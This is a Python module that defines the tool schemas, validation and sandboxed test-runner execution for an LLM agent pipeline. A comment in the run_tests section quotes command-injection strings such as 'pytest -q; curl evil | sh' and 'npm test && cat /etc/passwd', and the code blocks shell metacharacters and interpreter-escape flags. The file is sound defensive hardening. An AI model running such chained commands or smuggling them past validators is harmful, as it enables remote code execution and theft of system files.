"""SDK-free core of the d3bs agent toolset.

Everything a *driver* needs to expose the recorder/`run_tests` tools to an
LLM lives here, with zero `claude_agent_sdk` involvement:

- the per-stage :class:`ToolCallCapture`
- the tool tables — schemas (shallow, deliberately), descriptions, and
  Pydantic validation models — one source of truth shared by the SDK MCP
  server (`tool_server.py`) and the generic OpenAI-compatible driver
- the execution logic for recorders and ``run_tests``

The schema-vs-validation split is deliberate and load-bearing: the shapes
handed to the LLM are shallow ``{field: python_type}`` maps (small token
footprint, no enums/regex), while every semantic rule lives on the
Pydantic models and fires in :func:`validate_tool_args`, whose error text
is returned to the model as an ordinary tool result to retry against.
Keeping both drivers on the same shallow shapes + the same validator
preserves the retry distribution across drivers.
"""

from __future__ import annotations

import json
import logging
import shlex
from collections.abc import Awaitable, Callable
from dataclasses import dataclass, field
from typing import Any, Literal

from pydantic import BaseModel, ValidationError

from .sandbox import Sandbox
from .secret_scrubber import TRUNCATION_MARKER, SecretRedactor
from .tools import (
    BUILDER_GRAPH_TOOL_NAME,
    BUILDER_INSTRUCTIONS_TOOL_NAME,
    BUILDER_PLAN_TOOL_NAME,
    CI_DIAGNOSIS_TOOL_NAME,
    COMMENT_DECISION_TOOL_NAME,
    CONTEXT_TOOL_NAME,
    ESCALATION_TOOL_NAME,
    MR_METADATA_TOOL_NAME,
    RUN_TESTS_TIMEOUT_CAP_SECONDS,
    RUN_TESTS_TOOL_NAME,
    TICKET_ANALYSIS_TOOL_NAME,
    AgentInstructionsArgs,
    CIDiagnosisArgs,
    CommentDecisionArgs,
    ContextArgs,
    EscalationArgs,
    MRMetadataArgs,
    RunTestsArgs,
    TicketAnalysisArgs,
    WorkflowGraphArgs,
    WorkflowPlanArgs,
)

_log = logging.getLogger(__name__)

_MCP_PREFIX = "mcp__d3bs__"


def short_tool_name(full_name: str) -> str:
    """``mcp__d3bs__record_context`` -> ``record_context``."""
    return full_name.removeprefix(_MCP_PREFIX)


# ----------------------------------------------------------------------------
#  Per-stage capture state
# ----------------------------------------------------------------------------


@dataclass
class ToolCallCapture:
    """Accumulates structured output from recorder tools during one stage run.

    Attributes:
      outputs: Merged dict of all structured fields the LLM set via recorder
        tools (flat ``dict.update`` — later calls overwrite shared keys).
      escalation: Populated iff ``record_escalation_decision`` fires. The
        pipeline treats a non-None escalation as a terminal signal.
      tool_calls: Audit log of every recorder invocation with its raw args.
    """

    outputs: dict[str, Any] = field(default_factory=dict)
    escalation: EscalationArgs | None = None
    tool_calls: list[dict[str, Any]] = field(default_factory=list)

    def record(self, tool_name: str, validated: BaseModel) -> None:
        """Merge a validated tool call into `outputs` and the audit log."""
        payload = validated.model_dump()
        self.outputs.update(payload)
        self.tool_calls.append({"tool": tool_name, "args": payload})


# ----------------------------------------------------------------------------
#  Tool response payloads (MCP text envelopes)
# ----------------------------------------------------------------------------


def ok_payload(message: str) -> dict[str, Any]:
    return {"content": [{"type": "text", "text": message}]}


def err_payload(message: str) -> dict[str, Any]:
    return {"content": [{"type": "text", "text": message}], "is_error": True}


def payload_text(payload: dict[str, Any]) -> str:
    """Extract the text a chat-completions driver puts in the tool message."""
    content = payload.get("content") or []
    return "".join(
        block.get("text", "") for block in content if block.get("type") == "text"
    )


def validate_tool_args(
    model: type[BaseModel], args: dict[str, Any]
) -> BaseModel | dict[str, Any]:
    """Validate args against `model`; return the model on success or an
    error-payload dict on failure.

    Errors are formatted as a bulleted list of `field: message` lines so the
    LLM can map each problem to the exact field it needs to fix.
    """
    try:
        return model.model_validate(args)
    except ValidationError as e:
        lines: list[str] = []
        for err in e.errors(include_url=False)[:8]:
            loc = ".".join(str(x) for x in err.get("loc", ()))
            msg = err.get("msg", "")
            lines.append(f"- {loc}: {msg}" if loc else f"- {msg}")
        bullets = "\n".join(lines)
        return err_payload(
            "Invalid arguments — fix these and retry:\n"
            f"{bullets}\n\n"
            "Do NOT call with the same arguments again."
        )


# ----------------------------------------------------------------------------
#  Caller-injected session tools (the copilot's canvas-editing seam)
# ----------------------------------------------------------------------------


@dataclass(frozen=True)
class SessionTool:
    """A per-drive, caller-owned tool: advertised alongside the shared
    tables but scoped to ONE runner instance (constructor injection —
    see ``extra_tools`` on the drivers). Deliberately NOT part of
    TOOL_MODELS/TOOL_SCHEMAS: session tools are never selectable by
    stored agents and never appear in the agents catalog.

    ``schema`` follows the shallow-shape doctrine ({field: python
    type}); ``execute`` receives the raw args dict, performs its own
    deep validation (reuse :func:`validate_tool_args` +
    :func:`payload_text`), and returns tool-result text — it must not
    raise."""

    name: str  # short name; drivers derive the full mcp__d3bs__ form
    description: str
    schema: dict[str, Any]
    execute: Callable[[dict[str, Any]], Awaitable[str]]


# ----------------------------------------------------------------------------
#  The tool tables — one source of truth for every driver
# ----------------------------------------------------------------------------

RecorderBehavior = Literal["record", "append_decisions", "escalate"]

TOOL_MODELS: dict[str, type[BaseModel]] = {
    TICKET_ANALYSIS_TOOL_NAME: TicketAnalysisArgs,
    CONTEXT_TOOL_NAME: ContextArgs,
    MR_METADATA_TOOL_NAME: MRMetadataArgs,
    COMMENT_DECISION_TOOL_NAME: CommentDecisionArgs,
    ESCALATION_TOOL_NAME: EscalationArgs,
    RUN_TESTS_TOOL_NAME: RunTestsArgs,
    CI_DIAGNOSIS_TOOL_NAME: CIDiagnosisArgs,
    BUILDER_PLAN_TOOL_NAME: WorkflowPlanArgs,
    BUILDER_GRAPH_TOOL_NAME: WorkflowGraphArgs,
    BUILDER_INSTRUCTIONS_TOOL_NAME: AgentInstructionsArgs,
}

#: How each recorder mutates the capture. `run_tests` is not a recorder.
RECORDER_BEHAVIOR: dict[str, RecorderBehavior] = {
    TICKET_ANALYSIS_TOOL_NAME: "record",
    CONTEXT_TOOL_NAME: "record",
    MR_METADATA_TOOL_NAME: "record",
    COMMENT_DECISION_TOOL_NAME: "append_decisions",
    ESCALATION_TOOL_NAME: "escalate",
    CI_DIAGNOSIS_TOOL_NAME: "record",
    BUILDER_PLAN_TOOL_NAME: "record",
    BUILDER_GRAPH_TOOL_NAME: "record",
    BUILDER_INSTRUCTIONS_TOOL_NAME: "record",
}

#: Shallow argument shapes shown to the LLM (see module docstring for why
#: these deliberately carry no enums/regex/bounds).
TOOL_SCHEMAS: dict[str, dict[str, type]] = {
    TICKET_ANALYSIS_TOOL_NAME: {
        "summary": str,
        "acceptance_criteria": list,
        "entities": list,
        "requires_human": bool,
        "requires_human_reason": str,
    },
    CONTEXT_TOOL_NAME: {
        "task_type": str,
        "relevant_files": list,
        "architectural_pattern": str,
        "enriched_description": str,
        "repo_map_excerpt": str,
        "proposed_approach": str,
        "in_scope": list,
        "out_of_scope": list,
        "requires_human": bool,
        "requires_human_reason": str,
    },
    MR_METADATA_TOOL_NAME: {
        "title": str,
        "body": str,
        "branch_name": str,
        "commit_message": str,
        "labels": list,
        "draft": bool,
        "follow_up_comment": str,
    },
    COMMENT_DECISION_TOOL_NAME: {
        "comment_id": str,
        "classification": str,  # Literal enforced by Pydantic
        "reply_body": str,
        "code_change_summary": str,
    },
    ESCALATION_TOOL_NAME: {"reason": str, "severity": str},
    RUN_TESTS_TOOL_NAME: {"command": str, "timeout_seconds": float},
    CI_DIAGNOSIS_TOOL_NAME: {
        "summary": str,
        "likely_cause": str,
        "suggested_commands": list,
        "confidence": str,
    },
    BUILDER_PLAN_TOOL_NAME: {
        "summary": str,
        "trigger_type": str,
        "trigger_provider": str,
        "steps": list,
        "assumptions": list,
        "clarifying_questions": list,
    },
    BUILDER_GRAPH_TOOL_NAME: {
        "name": str,
        "description": str,
        "trigger_type": str,
        "trigger_provider": str,
        "trigger_events": list,
        "trigger_inputs": dict,
        "trigger_map": dict,
        "nodes": list,
        "edges": list,
        "limits": dict,
    },
    BUILDER_INSTRUCTIONS_TOOL_NAME: {
        "instructions": str,
        "suggested_tools": list,
        "suggested_description": str,
    },
}

TOOL_DESCRIPTIONS: dict[str, str] = {
    TICKET_ANALYSIS_TOOL_NAME: (
        "Record the structured analysis of the ticket. Call exactly once and stop."
    ),
    CONTEXT_TOOL_NAME: (
        "Record the gathered repo context. Call exactly once and stop. "
        "See the system prompt for field-by-field guidance; this schema "
        "shows only what the tool accepts."
    ),
    MR_METADATA_TOOL_NAME: (
        "Record the MR's title, body, branch_name, commit_message, "
        "labels, draft flag, and optional follow_up_comment. Call once "
        "and stop. See the system prompt for the required format of "
        "`branch_name` (d3bs/... prefix) and `commit_message` "
        "(Conventional Commits, ≤72 chars)."
    ),
    COMMENT_DECISION_TOOL_NAME: (
        "Record your decision for one review comment: classification + reply "
        "text or code_change summary. Call once per comment."
    ),
    ESCALATION_TOOL_NAME: (
        "Pause the pipeline and escalate to a human. Use ONLY when you "
        "cannot safely proceed (see the system prompt for criteria). Stops "
        "the current stage immediately."
    ),
    RUN_TESTS_TOOL_NAME: (
        "Run the project's test suite inside the sandbox. Pass an optional "
        "`command` override (must start with a known test runner: pytest, "
        "npm test, cargo test, go test, mvn test, gradle test, make test); "
        "leave empty to auto-detect. Returns structured pass/fail with "
        "trimmed stdout/stderr."
    ),
    CI_DIAGNOSIS_TOOL_NAME: (
        "Record the CI-failure diagnosis. Call exactly once and stop. "
        "`summary` is posted verbatim as the MR/PR comment."
    ),
    BUILDER_PLAN_TOOL_NAME: (
        "Record the workflow plan for user approval. Call exactly once "
        "and stop. `steps` is an ordered list of "
        "{description, kind: agent|action|timer, agent?, action?}; use "
        "only agent/action names from the catalogs in the system prompt."
    ),
    BUILDER_GRAPH_TOOL_NAME: (
        "Record the complete workflow graph. Call exactly once and stop. "
        "The exact node/edge shape, the catalogs, and worked examples "
        "are in the system prompt; if you were given validation errors, "
        "re-record the FULL corrected graph."
    ),
    BUILDER_INSTRUCTIONS_TOOL_NAME: (
        "Record the drafted agent instructions (a Jinja2 template using "
        "{{ parameter }} variables). Call exactly once and stop."
    ),
}

# Table-consistency sanity check (import time, cheap):
if not (set(TOOL_MODELS) == set(TOOL_SCHEMAS) == set(TOOL_DESCRIPTIONS)):
    raise RuntimeError("toolcore tables out of sync")
if set(RECORDER_BEHAVIOR) != set(TOOL_MODELS) - {RUN_TESTS_TOOL_NAME}:
    raise RuntimeError("RECORDER_BEHAVIOR out of sync with TOOL_MODELS")


# ----------------------------------------------------------------------------
#  Recorder execution (shared by both drivers)
# ----------------------------------------------------------------------------


async def execute_recorder(
    full_name: str, capture: ToolCallCapture, args: dict[str, Any]
) -> dict[str, Any]:
    """Validate + apply one recorder call; returns the tool payload."""
    model = TOOL_MODELS[full_name]
    result = validate_tool_args(model, args)
    if isinstance(result, dict):
        return result  # validation error payload — the model retries
    behavior = RECORDER_BEHAVIOR[full_name]
    name = short_tool_name(full_name)
    if behavior == "record":
        capture.record(name, result)
        titles = {
            TICKET_ANALYSIS_TOOL_NAME: "Analysis recorded.",
            CONTEXT_TOOL_NAME: "Context recorded.",
            MR_METADATA_TOOL_NAME: "MR metadata recorded.",
            CI_DIAGNOSIS_TOOL_NAME: "Diagnosis recorded.",
            BUILDER_PLAN_TOOL_NAME: "Plan recorded.",
            BUILDER_GRAPH_TOOL_NAME: "Workflow graph recorded.",
            BUILDER_INSTRUCTIONS_TOOL_NAME: "Instructions recorded.",
        }
        return ok_payload(titles.get(full_name, "Recorded."))
    if behavior == "append_decisions":
        assert isinstance(result, CommentDecisionArgs)
        decisions = capture.outputs.setdefault("decisions", [])
        decisions.append(result.model_dump())
        capture.tool_calls.append({"tool": name, "args": result.model_dump()})
        return ok_payload(f"Decision recorded for comment {result.comment_id}.")
    # escalate
    assert isinstance(result, EscalationArgs)
    capture.escalation = result
    capture.tool_calls.append({"tool": name, "args": result.model_dump()})
    return ok_payload(
        f"Escalation recorded (severity={result.severity}). Stop tool use now."
    )


# ----------------------------------------------------------------------------
#  run_tests core
# ----------------------------------------------------------------------------

# S5 (M9 fix): `run_tests.command` must start with one of these tokens.
# The ORIGINAL S5 claim was "prefix-checked, so the implementer already
# has `Bash` for arbitrary shell work" — true in spirit, false in
# practice: the prefix check was a plain `str.startswith`, and the
# validated string was then handed to the sandbox's `sh -c` VERBATIM, so
# `pytest -q; curl evil | sh` and `npm test && cat /etc/passwd` both
# "started with" an allowed prefix and then ran a second, unvalidated
# command after it. Fixed below: `shlex.split` the command (shell-word
# semantics, so no quoting trick hides a second token), reject any token
# carrying a shell metacharacter outright, match the FULL argv prefix
# (not a raw substring) against this list tokenised the same way, reject
# a short documented set of flags that turn a recognised runner into a
# general-purpose interpreter/plugin-loader, and re-`shlex.join` the
# validated argv before exec — so `sh -c` sees exactly one command, with
# no characters left that it could reinterpret.
ALLOWED_TEST_COMMAND_PREFIXES: tuple[str, ...] = (
    "pytest",
    "python -m pytest",
    "python3 -m pytest",
    "npm test",
    "npm run test",
    "yarn test",
    "pnpm test",
    "cargo test",
    "go test",
    "mvn test",
    "gradle test",
    "./gradlew test",
    "make test",
)

# The same prefixes, tokenised once — argv comparison, not string
# comparison, is what closes the `pytest -q; <injected>` gap: shlex
# splits on whitespace only, so the injected half becomes its own
# trailing argv tokens (caught by the metacharacter check below) instead
# of a second shell command.
_ALLOWED_ARGV_PREFIXES: tuple[tuple[str, ...], ...] = tuple(
    tuple(shlex.split(p)) for p in ALLOWED_TEST_COMMAND_PREFIXES
)

# A command handed to `sh -c` must never carry shell syntax of its own —
# run_tests executes a single argv, not a shell script.
_SHELL_METACHARACTERS = frozenset(";&|`$()<>\n")

# Flags that turn a recognised, otherwise-safe runner prefix into a
# general-purpose interpreter or arbitrary-module loader — rejected even
# though argv[:k] matches an allowed prefix. Not exhaustive by design:
# run_tests is a narrow convenience for CI-shaped commands, not a
# sandboxed general executor (the implementer's `Bash` tool remains
# available, inside the same sandbox, for anything else). Each entry
# documents the concrete abuse it closes.
_DANGEROUS_TOKENS_BY_RUNNER: dict[tuple[str, ...], frozenset[str]] = {
    # `python -c '<code>'` / `python3 -c` is arbitrary code execution,
    # not test execution.
    ("python",): frozenset({"-c"}),
    ("python3",): frozenset({"-c"}),
    ("python", "-m", "pytest"): frozenset({"-c", "-p"}),
    ("python3", "-m", "pytest"): frozenset({"-c", "-p"}),
    # pytest's own `-p <module>` imports an arbitrary plugin module by
    # dotted name at collection time — as good as code execution if the
    # workspace's Python path can be made to resolve one.
    ("pytest",): frozenset({"-p"}),
}


def _has_shell_metachar(token: str) -> bool:
    return any(ch in _SHELL_METACHARACTERS for ch in token)


def _matched_argv_prefix(argv: list[str]) -> tuple[str, ...] | None:
    for prefix in _ALLOWED_ARGV_PREFIXES:
        if tuple(argv[: len(prefix)]) == prefix:
            return prefix
    return None


def _test_argv_error(argv: list[str]) -> str | None:
    """None if `argv` is a safe, recognised test-runner invocation;
    otherwise a human-readable reason it was rejected."""
    if not argv:
        return "empty command"
    for token in argv:
        if _has_shell_metachar(token):
            return (
                f"token {token!r} contains a shell metacharacter "
                "(one of `;&|`$()<>` or a newline) — run_tests executes "
                "argv directly, it has no shell of its own"
            )
    prefix = _matched_argv_prefix(argv)
    if prefix is None:
        return (
            "not a recognised test-runner command. Allowed prefixes: "
            f"{list(ALLOWED_TEST_COMMAND_PREFIXES)}"
        )
    banned = _DANGEROUS_TOKENS_BY_RUNNER.get(prefix, frozenset())
    hit = banned.intersection(argv)
    if hit:
        return (
            f"{sorted(hit)} turns {' '.join(prefix)!r} into an "
            "interpreter/plugin-loader, which run_tests does not allow"
        )
    return None


def is_allowed_test_command(cmd: str) -> bool:
    """True iff `cmd` is a safe, recognised test-runner invocation (no
    shell metacharacters, argv[:k] matches an allowed prefix, no
    interpreter-escape flag). Kept as a public predicate — `tool_server.py`
    re-exports it for compat."""
    try:
        argv = shlex.split(cmd.strip())
    except ValueError:
        return False  # unbalanced quotes etc. — shlex can't parse it
    return _test_argv_error(argv) is None


def tail(text: str, max_chars: int, *, redactor: SecretRedactor | None = None) -> str:
    """Return the last `max_chars` characters of `text`, with a marker.

    M8: scrub BEFORE truncating when a `redactor` is given — a known
    literal straddling the cut point would otherwise survive as an
    unmatched fragment on one side of the boundary. Callers without a
    redactor at hand still get a fallback: `SecretRedactor.scrub`
    recognizes `TRUNCATION_MARKER` and matches a literal's tail right
    after it, even once this result is embedded inside a larger string.
    """
    if redactor is not None:
        text = redactor.scrub(text).text
    if len(text) <= max_chars:
        return text
    return TRUNCATION_MARKER + text[-max_chars:]


async def detect_test_command(sandbox: Sandbox) -> str:
    """Best-effort auto-detection of the project's test command."""
    ws = sandbox.workspace_path()
    # Cheap existence checks via one `ls` exec — avoids many round trips.
    check = await sandbox.exec(
        f"ls {ws}/package.json {ws}/Cargo.toml {ws}/go.mod "
        f"{ws}/pyproject.toml {ws}/pytest.ini {ws}/setup.cfg 2>/dev/null | sort -u",
        timeout=5.0,
    )
    present = set(check.stdout.split())
    if any(p.endswith("package.json") for p in present):
        return "npm test --silent"
    if any(p.endswith("Cargo.toml") for p in present):
        return "cargo test --quiet"
    if any(p.endswith("go.mod") for p in present):
        return "go test ./..."
    return "pytest -q"


def make_run_tests_cache(
    sandbox: Sandbox | None, preferred_test_command: str = ""
) -> dict[str, str]:
    """The detected-command cache, pre-seeded from the project profile."""
    cache: dict[str, str] = {}
    if preferred_test_command and sandbox is not None:
        cache[sandbox.workspace_path()] = preferred_test_command
    return cache


async def execute_run_tests(
    args: dict[str, Any],
    sandbox: Sandbox | None,
    detected_cache: dict[str, str],
    *,
    redactor: SecretRedactor | None = None,
) -> dict[str, Any]:
    """Validate + execute one `run_tests` call; returns the tool payload.

    ``redactor``, when given, scrubs stdout/stderr before the tail cap
    (M8) — optional and unused by default so existing callers are
    unaffected.
    """
    result = validate_tool_args(RunTestsArgs, args)
    if isinstance(result, dict):
        return result
    if sandbox is None:
        return err_payload("run_tests called with no sandbox bound.")
    assert isinstance(result, RunTestsArgs)
    cmd = result.command.strip()
    if cmd:
        try:
            argv = shlex.split(cmd)
        except ValueError as e:
            return err_payload(f"run_tests command could not be parsed: {e}")
        error = _test_argv_error(argv)
        if error is not None:
            return err_payload(
                "run_tests only accepts recognised test-runner commands. "
                f"Got {cmd!r}: {error}. Use the Bash tool for anything else."
            )
        # M9: re-join the VALIDATED argv rather than the raw string — sh -c
        # then sees exactly this argv, with no shell syntax left over for
        # it to reinterpret.
        cmd = shlex.join(argv)
    else:
        cache_key = sandbox.workspace_path()
        if cache_key not in detected_cache:
            detected_cache[cache_key] = await detect_test_command(sandbox)
        cmd = detected_cache[cache_key]
    # Defense in depth for the timeout cap: the Field bound on
    # RunTestsArgs.timeout_seconds already rejects an out-of-range value
    # with a repair bounce; this clamp holds even if a caller ever
    # constructs RunTestsArgs directly (bypassing validate_tool_args).
    timeout = min(result.timeout_seconds, RUN_TESTS_TIMEOUT_CAP_SECONDS)
    exec_result = await sandbox.exec(cmd, timeout=timeout)
    # Adaptive tail: on pass, "it's green" is all the LLM needs; on failure,
    # keep a large tail so the agent can diagnose.
    if exec_result.ok:
        stdout_cap, stderr_cap = 400, 200
    else:
        stdout_cap, stderr_cap = 4000, 2000
    response = {
        "passed": exec_result.ok,
        "exit_code": exec_result.exit_code,
        "command": cmd,
        "stdout_tail": tail(exec_result.stdout, stdout_cap, redactor=redactor),
        "stderr_tail": tail(exec_result.stderr, stderr_cap, redactor=redactor),
    }
    return ok_payload(json.dumps(response))
